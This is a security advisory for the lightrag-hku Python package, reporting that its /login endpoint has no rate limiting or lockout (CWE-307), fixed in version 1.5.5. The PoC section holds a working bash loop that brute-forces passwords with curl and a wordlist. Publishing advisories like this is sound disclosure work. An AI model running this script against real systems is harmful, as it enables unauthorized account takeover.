---
id: "ghsa-frch-4w6v-q5xx"
title: "GHSA-frch-4w6v-q5xx: lightrag-hku: No Rate Limiting on /login Endpoint Allows Brute-Force Attacks"
aliases:
  - "GHSA-frch-4w6v-q5xx"
  - "CVE-2026-85734"
order: 79739077
ghsa:
  id: "GHSA-frch-4w6v-q5xx"
  severity: "CRITICAL"
  published: "2026-09-22T20:40:22Z"
  modified: "2026-09-22T20:40:22Z"
  ecosystems:
    - "PyPI"
  packages:
    - "lightrag-hku"
  cwes:
    - "CWE-307"
---

# GHSA-frch-4w6v-q5xx: lightrag-hku: No Rate Limiting on /login Endpoint Allows Brute-Force Attacks

| Field | Value |
| --- | --- |
| Advisory | GHSA-frch-4w6v-q5xx |
| Aliases | CVE-2026-85734 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-307](https://cwe.mitre.org/data/definitions/307.html) |
| Published | 2026-09-22T20:40:22Z |
| Modified | 2026-09-22T20:40:22Z |
| Reviewed by GitHub | 2026-09-22T20:40:22Z |
| Published by NVD | 2026-09-22T17:17:27Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | lightrag-hku | introduced 0, fixed 1.5.5 |  |

## Details

##### Summary
The POST /login endpoint has no rate limiting, account lockout, or delay on failed attempts. An attacker can submit unlimited password guesses at full network speed.

##### Details

```python
# lightrag/api/lightrag_server.py:2161
@app.post("/login")
async def login(form_data: OAuth2PasswordRequestForm = Depends()):
    if not auth_handler.verify_password(username, form_data.password):
        raise HTTPException(status_code=401, detail="Incorrect credentials")
    # No: rate limit / lockout / backoff / CAPTCHA / attempt counter
```

A search for slowapi, rate_limit, lockout, or throttle in lightrag/api/ returns zero results.

##### PoC

```bash
# Brute-force /login with a wordlist, no throttling
while IFS= read -r pass; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST http://<TARGET>:9621/login \
    -d "username=admin&password=${pass}")
  [ "$code" = "200" ] && echo "[FOUND] $pass" && break
done < /usr/share/wordlists/rockyou.txt
```

##### Impact
Improper restriction of authentication attempts. Any network-reachable attacker can brute-force user passwords without restriction. Once credentials are recovered, the attacker gains full authenticated access to all documents, knowledge graph, and administrative operations.

## References

- WEB: <https://github.com/HKUDS/LightRAG/security/advisories/GHSA-frch-4w6v-q5xx>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85734>
- WEB: <https://github.com/HKUDS/LightRAG/pull/3424>
- WEB: <https://github.com/HKUDS/LightRAG/commit/135bc9056e9ecd800c1abe2f2ce24d1a86622a54>
- PACKAGE: <https://github.com/HKUDS/LightRAG>
- WEB: <https://github.com/HKUDS/LightRAG/releases/tag/v1.5.5>
